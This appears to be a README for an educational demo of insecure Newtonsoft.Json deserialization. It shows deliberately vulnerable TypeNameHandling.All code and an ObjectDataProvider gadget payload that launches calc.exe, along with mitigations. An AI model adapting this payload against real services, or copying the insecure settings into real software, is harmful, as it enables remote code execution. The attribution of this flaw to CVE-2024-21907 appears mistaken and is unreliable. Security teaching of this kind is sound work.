# NewtonsoftCase - Newtonsoft.Json RCE Vulnerability Demo

## Overview

This project demonstrates a **Remote Code Execution (RCE)** vulnerability in vulnerable versions of Newtonsoft.Json (CVE-2024-21907 and related vulnerabilities) when using insecure deserialization settings.

## ⚠️ Warning

**This project is for educational and security awareness purposes only.** The vulnerable code patterns shown here should **NEVER** be used in production applications.

## Vulnerability Details

### Affected Package
- **Package**: Newtonsoft.Json
- **Vulnerable Version**: 12.0.2 (and earlier versions)
- **CVE**: CVE-2024-21907 (and related TypeNameHandling vulnerabilities)
- **Fixed Version**: 13.0.1+

### The Problem

The vulnerability exists when `TypeNameHandling` is set to values other than `None` (e.g., `TypeNameHandling.All`, `TypeNameHandling.Auto`, `TypeNameHandling.Objects`, or `TypeNameHandling.Arrays`). This allows an attacker to:

1. **Instantiate arbitrary .NET types** by controlling the `$type` property in JSON
2. **Execute arbitrary code** through gadget chains (e.g., `ObjectDataProvider`)
3. **Launch external processes** (as demonstrated in this project)

## How This Demo Works

### The Vulnerable Code

```csharp
var settings = new JsonSerializerSettings
{
    TypeNameHandling = TypeNameHandling.All  // ⚠️ DANGEROUS!
};

var result = JsonConvert.DeserializeObject(json, settings);
```

### Attack Vectors Demonstrated

#### 1. Internal Class Instantiation
The `test.json` file shows how to instantiate internal classes:

```json
{
    "$type": "NewtonsoftCase.HiddenClass, NewtonsoftCase"
}
```

This triggers the `HiddenClass` constructor, demonstrating type instantiation control.

#### 2. Remote Code Execution via ObjectDataProvider
The more dangerous example launches Calculator:

```json
{
    "$type": "System.Windows.Data.ObjectDataProvider, PresentationFramework...",
    "MethodName": "Start",
    "MethodParameters": {
        "$type": "System.Collections.ArrayList, mscorlib...",
        "$values": [ "calc.exe" ]
    },
    "ObjectInstance": {
        "$type": "System.Diagnostics.Process, System"
    }
}
```

This exploits the `ObjectDataProvider` gadget to execute `calc.exe` during deserialization.

## Running the Demo

### Prerequisites
- .NET 8.0 SDK
- Windows (for WPF/ObjectDataProvider gadget)

### Steps

1. Build the project:
   ```bash
   dotnet build
   ```

2. Run the application:
   ```bash
   dotnet run
   ```

3. **Expected Result**: The Calculator application will launch, demonstrating successful RCE.

## Mitigation

### ✅ Recommended Fixes

1. **Upgrade Newtonsoft.Json**:
   ```xml
   <PackageReference Include="Newtonsoft.Json" Version="13.0.3" />
   ```

2. **Never Use Insecure TypeNameHandling**:
   ```csharp
   // ✅ SAFE - Default and recommended
   var settings = new JsonSerializerSettings
   {
       TypeNameHandling = TypeNameHandling.None
   };
   ```

3. **Use SerializationBinder** (if type handling is absolutely required):
   ```csharp
   var settings = new JsonSerializerSettings
   {
       TypeNameHandling = TypeNameHandling.Auto,
       SerializationBinder = new SafeSerializationBinder() // Whitelist allowed types
   };
   ```

4. **Consider System.Text.Json**:
   For new projects, consider using `System.Text.Json` which doesn't support type handling by default and is more secure.

## Security Impact

- **Severity**: CRITICAL
- **Attack Vector**: Network/Local
- **Privileges Required**: None
- **User Interaction**: None (if application processes untrusted JSON)

### Real-World Scenarios

This vulnerability can be exploited when:
- Web APIs deserialize user-provided JSON with insecure settings
- Applications process JSON from untrusted sources (files, network, databases)
- Message queue consumers deserialize messages without proper validation

## References

- [CVE-2024-21907](https://nvd.nist.gov/vuln/detail/CVE-2024-21907)
- [Newtonsoft.Json Security Advisory](https://github.com/advisories/GHSA-5crp-9r3c-p9vr)
- [OWASP Deserialization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html)

## Testing with Security Tools

This project can be used to demonstrate vulnerability detection with:
- **Snyk**: `snyk test` will identify the vulnerable package
- **OWASP Dependency-Check**
- **GitHub Dependabot**
- **Visual Studio dependency scanning**

## License

This project is for educational purposes only. Use responsibly.

## Disclaimer

The code in this repository contains intentional security vulnerabilities for demonstration purposes. Do not deploy this code in any production environment or use it maliciously. The authors are not responsible for any misuse of this demonstration.
